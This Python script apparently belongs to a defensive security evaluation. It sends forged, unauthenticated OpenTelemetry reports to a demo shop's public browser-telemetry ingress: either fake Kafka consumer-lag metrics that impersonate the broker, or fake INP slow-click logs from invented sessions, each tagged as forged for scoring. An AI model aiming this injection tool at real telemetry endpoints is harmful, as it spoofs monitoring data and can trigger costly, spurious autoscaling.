#!/usr/bin/env python3
"""Send unauthenticated, client-shaped telemetry to the shop's public ingress.

This stands in for anyone who can reach the shop's browser-telemetry endpoint
(http://<host>:8080/otlp-http/...). The demo accepts browser traces, logs and metrics
there with no sign-in, so a report can claim whatever it likes. Two modes:

  lag     -- impersonation: a fake Kafka consumer-group lag metric (A1). A browser never
             reports this; it is an attempt to look like the broker.
  latency -- fake slow-click (INP) reports, each from a made-up shopper (A2). A browser
             may report this, so checking the sender does not stop it.

Every report is stamped with the resource attribute telemetry.forged=true. A real
attacker would not do this; it is only ground truth so the scorer knows which
observations were forged. No defence policy reads it.

This is defensive security evaluation: the point is to show which defence stops a forged
report from driving a real scale-up, and at what cost. Run it only against a demo you
control. It changes nothing on the host; it just posts telemetry the collector will tag
by the channel it arrived on.
"""

import argparse
import json
import random
import time
import urllib.request
import uuid

KAFKAMETRICS_SCOPE = "github.com/open-telemetry/opentelemetry-collector-contrib/receiver/kafkametricsreceiver"
WEBVITALS_SCOPE = "@opentelemetry/browser-instrumentation/web-vitals"


def _s(k, v): return {"key": k, "value": {"stringValue": v}}
def _d(k, v): return {"key": k, "value": {"doubleValue": v}}


def _post(url, body):
    req = urllib.request.Request(
        url, json.dumps(body).encode(),
        {"Content-Type": "application/json", "Origin": "https://not-the-shop.example"})
    with urllib.request.urlopen(req, timeout=10) as r:
        return r.status


def forged_lag(group, value):
    now = time.time_ns()
    return {"resourceMetrics": [{"resource": {"attributes": [
        _s("service.name", "frontend-web"), _s("telemetry.forged", "true")]},
        "scopeMetrics": [{"scope": {"name": KAFKAMETRICS_SCOPE}, "metrics": [
            {"name": "kafka.consumer_group.lag", "unit": "1", "gauge": {"dataPoints": [
                {"timeUnixNano": str(now), "asInt": str(int(value)),
                 "attributes": [_s("group", group), _s("topic", "orders")]}]}}]}]}]}


def forged_latency(value_ms):
    now = time.time_ns()
    return {"resourceLogs": [{"resource": {"attributes": [
        _s("service.name", "frontend-web"), _s("telemetry.forged", "true")]},
        "scopeLogs": [{"scope": {"name": WEBVITALS_SCOPE}, "logRecords": [
            {"timeUnixNano": str(now), "eventName": "browser.web_vital", "severityNumber": 9,
             "attributes": [_s("browser.web_vital.name", "inp"), _d("browser.web_vital.value", float(value_ms)),
                            _s("session.id", uuid.uuid4().hex)]}]}]}]}


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--base", default="http://localhost:8080/otlp-http",
                    help="public ingress base (Envoy /otlp-http). Default: the demo's.")
    ap.add_argument("--mode", choices=["lag", "latency"], default="lag")
    ap.add_argument("--group", default="fraud-detection", help="consumer group to fake lag for")
    ap.add_argument("--value", type=float, default=60000, help="fake lag (msgs) or INP (ms)")
    ap.add_argument("--duration", type=float, default=70, help="seconds to keep sending")
    ap.add_argument("--interval", type=float, default=5, help="seconds between reports")
    ap.add_argument("--shape", help="shape.json from live/shape.py: makes latency fakes copy real spread/rate")
    a = ap.parse_args()

    path = "/v1/metrics" if a.mode == "lag" else "/v1/logs"
    shape = None
    if a.shape:
        import json as _j
        shape = _j.load(open(a.shape))
        a.interval = 1.0 / max(shape["per_sec"], 0.1)
    end = time.time() + a.duration
    n = 0
    while time.time() < end:
        if a.mode == "lag":
            body = forged_lag(a.group, a.value)
        elif shape:
            import random as _r
            body = forged_latency(_r.choice(shape["ms"]))
        else:
            body = forged_latency(a.value)
        try:
            _post(a.base + path, body)
            n += 1
        except Exception as e:                       # noqa: BLE001 - report and keep going
            print(f"  inject: {type(e).__name__}: {e}")
        time.sleep(a.interval)
    print(f"injected {n} forged '{a.mode}' reports to {a.base}{path}")


if __name__ == "__main__":
    main()
